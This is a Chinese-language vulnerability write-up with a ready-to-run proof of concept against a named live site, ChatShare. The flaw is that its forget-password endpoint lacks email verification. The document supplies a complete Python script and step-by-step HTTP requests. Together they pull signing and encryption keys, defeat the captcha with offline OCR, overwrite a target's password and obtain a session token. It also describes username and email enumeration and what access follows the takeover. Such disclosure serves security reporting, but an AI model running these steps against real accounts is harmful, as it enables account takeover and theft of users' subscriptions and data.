# ChatShare 找回密码接口无邮箱验证 → 仅凭「用户名 + 注册邮箱」即可接管账号

入口：`https://ai.chatshare.biz/share-login/v1/user/auth/forget`（同域群 `admin. / api. / pay. / shop.` 为同一应用）
归类：auth-bypass ｜ 严重度：high ｜ 类型：可直接复现的 POC

---

## 一、原理

找回密码接口与同站注册接口 `POST /share-login/v1/user/auth/register` **完全同构**，请求体只有三个字段：

```json
{"email": "...", "username": "...", "password": "<base64(iv16 || AES-256-CFB(passwordAKey, iv, 新口令))>"}
```

外加请求头 `X-Captcha-Id` / `X-Captcha-Code`（图形验证码）与 HMAC 签名头。

**整个流程不存在任何邮箱所有权证明**：没有「发送邮箱验证码」前置步骤，请求体里也没有 `email_code` 之类字段。服务端只比对 `username` 与 `email` 是否为同一账号，匹配即把口令覆写为请求里的新值，并当场返回一个新的 JWT 会话。

两道前置「闸门」均可离线自动化：

| 闸门 | 实现 | 可自动化性 |
|---|---|---|
| 图形验证码 | `GET /share-login/v1/security/captcha` → base64 PNG | ddddocr 离线识别，本轮 4/4 通过 |
| 请求签名 | `POST /share-login/v1/security/handshake` 零鉴权下发 `keyId`/`secret`/`passwordAKey`，前端明文公式自算 | 完全可离线计算，不构成访问控制 |

因此：**知道「用户名 + 注册邮箱」= 可改密 + 拿到合法会话**。

## 二、完整脚本（单文件，可直接跑）

```python
#!/usr/bin/env python3
# Chatshare /share-login/v1/user/auth/forget 零邮箱验证改密 POC
# 依赖: pip install requests pycryptodome ddddocr
# 用法: python3 chatshare_forget_takeover.py https://<HOST> <用户名> <注册邮箱> <新口令>
import os, sys, json, time, hmac, base64, hashlib, secrets

# 必须直连：该域经 mitm 代理会 TLS 失败/响应被改写，得到全阴性假结论
for k in ("https_proxy", "http_proxy", "all_proxy", "HTTPS_PROXY", "HTTP_PROXY", "ALL_PROXY"):
    os.environ.pop(k, None)

import requests
from Crypto.Cipher import AES

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://ai.chatshare.biz"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
b64url = lambda b: base64.urlsafe_b64encode(b).decode().rstrip("=")


def sess():
    s = requests.Session()
    s.trust_env = False
    s.proxies = {"http": None, "https": None}
    s.headers.update({"User-Agent": UA, "Accept": "application/json",
                      "Origin": BASE, "Referer": BASE + "/login"})
    return s


def handshake(s):
    """零鉴权取签名密钥与口令加密密钥，并按 serverTime 记下本地时钟偏差基准"""
    d = s.post(BASE + "/share-login/v1/security/handshake", data="{}",
               headers={"content-type": "application/json"}, timeout=20).json()["respData"]
    d["_receivedAt"] = int(time.time())
    return d


def sign(h, method, path, body_str=""):
    """X-Req-Sign = base64url(HMAC-SHA256(secret, ts\\n nonce\\n METHOD\\n path\\n base64url(sha256(body))))"""
    ts = int(time.time()) + (h["serverTime"] - h["_receivedAt"])
    nonce = "".join(c for c in base64.b64encode(secrets.token_bytes(12)).decode() if c.isalnum())[:16]
    msg = "\n".join([str(ts), nonce, method.upper(), path,
                     b64url(hashlib.sha256(body_str.encode()).digest())])
    return {"X-Req-Ts": str(ts), "X-Req-Nonce": nonce,
            "X-Req-Sign": b64url(hmac.new(h["secret"].encode(), msg.encode(), hashlib.sha256).digest()),
            "X-Req-KeyId": h["keyId"], "content-type": "application/json"}


def enc_pwd(plain, password_a_key):
    """password = base64(iv16 || AES-256-CFB(passwordAKey, iv, 明文))"""
    iv = secrets.token_bytes(16)
    return base64.b64encode(
        iv + AES.new(password_a_key.encode(), AES.MODE_CFB, iv=iv, segment_size=128)
                  .encrypt(plain.encode())).decode()


def captcha(s):
    """图形码一次性，识别错必须重取新的 captchaId"""
    import ddddocr
    j = s.get(BASE + "/share-login/v1/security/captcha", timeout=20).json()["respData"]
    code = ddddocr.DdddOcr(show_ad=False).classification(
        base64.b64decode(j["image"].split(",", 1)[1]))
    return j["captchaId"], code


def forget(username, email, newpwd):
    """核心：请求体不含任何邮箱验证码字段，匹配即在服务端覆写口令并回吐新 JWT"""
    s = sess()
    h = handshake(s)
    cid, code = captcha(s)
    body = {"email": email, "username": username, "password": enc_pwd(newpwd, h["passwordAKey"])}
    bs = json.dumps(body, separators=(",", ":"))          # 实际发出的字节串，签名必须对它算
    hd = sign(h, "POST", "/share-login/v1/user/auth/forget", bs)
    hd["X-Captcha-Id"] = cid
    hd["X-Captcha-Code"] = code
    r = s.post(BASE + "/share-login/v1/user/auth/forget", data=bs, headers=hd, timeout=25)
    return r


def login(username, password):
    s = sess()
    h = handshake(s)
    bs = json.dumps({"username": username, "password": enc_pwd(password, h["passwordAKey"])},
                    separators=(",", ":"))
    return s.post(BASE + "/share-login/v1/user/auth/login", data=bs,
                  headers=sign(h, "POST", "/share-login/v1/user/auth/login", bs), timeout=25)


if __name__ == "__main__":
    if len(sys.argv) < 5:
        print(__doc__)
        sys.exit(1)
    user, mail, newpwd = sys.argv[2], sys.argv[3], sys.argv[4]
    r = forget(user, mail, newpwd)
    print("[forget]", r.status_code, r.text[:300])
    r2 = login(user, newpwd)
    print("[login ]", r2.status_code, r2.text[:200])
```

## 三、手工复现（五步）

**Step 0 — 确认前端契约（版本对齐，必做）**

从前端 chunk（如 `chunks/forget-<hash>.js`）里 grep forget 的请求体字段，应只见 `email` / `username` / `password` + `X-Captcha-*`，**无 `email_code` 字段、无「发送验证码」前置接口**。版本一变此条可能不适用。

**Step 1 — 取签名与口令加密密钥（零鉴权）**

```
POST /share-login/v1/security/handshake HTTP/2
Host: ai.chatshare.biz
content-type: application/json

{}
```

```
200 {"isSuccess":true,"msg":"ok","respData":{"keyId":"...","secret":"...","expiresAt":...,"serverTime":...,"passwordAKey":"<以当次回显为准>"}}
```

签名公式：`X-Req-Sign = base64url(HMAC-SHA256(secret, ts \n nonce \n METHOD \n path \n base64url(sha256(body))))`。
`ts` 必须用 `serverTime - 本地收到时刻` 校正；`nonce` 每次更换。

**Step 2 — 取图形验证码并离线识别**

```
GET /share-login/v1/security/captcha HTTP/2
Host: ai.chatshare.biz
```

```
200 {"isSuccess":true,"respData":{"captchaId":"...","image":"data:image/png;base64,iVBOR..."}}
```

ddddocr 识别 → code。**captchaId 一次性**，识别错要重取，不能拿旧 id 重试。

**Step 3 — 核心：直接改密（请求体无任何邮箱验证码）**

```
POST /share-login/v1/user/auth/forget HTTP/2
Host: ai.chatshare.biz
X-Req-Ts: <ts>
X-Req-Nonce: <16 alnum>
X-Req-Sign: <按上式自算>
X-Req-KeyId: <keyId>
X-Captcha-Id: <captchaId>
X-Captcha-Code: <ddddocr 结果>
content-type: application/json

{"email":"<目标注册邮箱>","username":"<目标用户名>","password":"<base64(iv16||AES-256-CFB(passwordAKey,iv,<新口令>))>"}
```

```
200 {"isSuccess":true,"msg":"成功！","respData":"<新 JWT>"}
Set-Cookie: token=<同一 JWT>
```

**Step 4 — 落地复核（证明是真实覆写，不是空操作）**

```
POST /share-login/v1/user/auth/login HTTP/2
Host: ai.chatshare.biz
content-type: application/json

{"username":"<目标用户名>","password":"<base64(AES-256-CFB(passwordAKey, <新口令>))>"}
```

新口令 `200 {"isSuccess":true,...}`，且改密前旧口令已失效 → 口令被真实覆写。

**Step 5 — 三态差分（oracle 证据）**

| 请求 | 响应 |
|---|---|
| 正确用户名 + 错误邮箱 | 200 `{"isSuccess":false,"msg":"邮箱不匹配，请检查后重试！"}` |
| 不存在用户名 | 200 `{"isSuccess":false,"msg":"用户不存在，请检查后重试！"}` |
| 正确用户名 + 正确邮箱 | 200 `{"isSuccess":true,"msg":"成功！","respData":"<JWT>"}` |

三条文案互不相同 → 可在线判定「用户名是否存在」「该邮箱是否属于该用户名」。
另：注册接口重复用户名回「用户名已经存在或无法使用，请更换一个！」，可先做纯用户名枚举。

## 四、失败时最常见的六个原因

1. **走了代理（最高频）** —— 平台 mitm 代理对该域不可用，表现为 TLS 握手失败或响应被改写 → 全阴性假结论。必须 `--noproxy '*'` / `trust_env=False`。
2. **签名时间窗** —— `X-Req-Ts` 未用 `serverTime` 校正；`nonce` 重复；对 `body` 做了二次 `json.dumps` 导致哈希不一致（签名必须对**实际发出的字节串**计算）。
3. **口令未加密** —— `password` 必须是 `base64(iv16 || AES-256-CFB 密文)`，传明文必失败；`passwordAKey` 以当次 handshake 回显为准，不要抄死值。
4. **图形码** —— 一次性，识别错误被「验证码错误」拒后要**重取新 captchaId**（本轮 4/4 通过）。
5. **实例/版本不同** —— 若三态文案变成同形，说明该校验逻辑被改过：oracle 不成立，但改密主链仍以「200 + 新 JWT + 旧口令失效」单独判定。
6. **密码策略** —— 6~18 位字母数字，验证者自设值需符合。

## 五、影响与边界

- **完整账号接管**：无需登录、无需收信能力、无需人工，持 username+email 即可改密并取得合法 JWT。
- **接管后横向面**：持该会话可读 `/user/home/detail`、`/user/home/top|message|notice`；账号有有效订阅时经 `/user/home/enter` 换取上游通道地址（会员凭证面）。
- **凭据对在线校准**：三态文案 + 注册接口的用户名枚举，可在无凭据情况下逐步逼近有效「用户名+邮箱」对。
- **反自动化整体失效**：同一套 handshake + captcha 组件已被证实可无限自动注册，本接口只是把「自动注册」升级为「自动接管既有账号」。
- **定 high**：无邮箱二次验证的凭证重置是可直接接管账号的认证缺陷；若目标为运营/管理员账号，则直接构成后台权限入口。
- **诚实标注**：本轮只对自建账号自证，未对真实用户/管理员账号执行改密，故不声称已接管任何他人账号；未测该接口频控（3 发未触发）；密码框有 6~18 位字母数字长度限制但不影响验证者自设值。

## 六、证伪条件

1. 正确邮箱提交后若回「需要邮箱验证码」或不下发新 JWT → 不成立。
2. 若旧口令在新口令生效后仍可登录 → 未真实覆写（空操作）。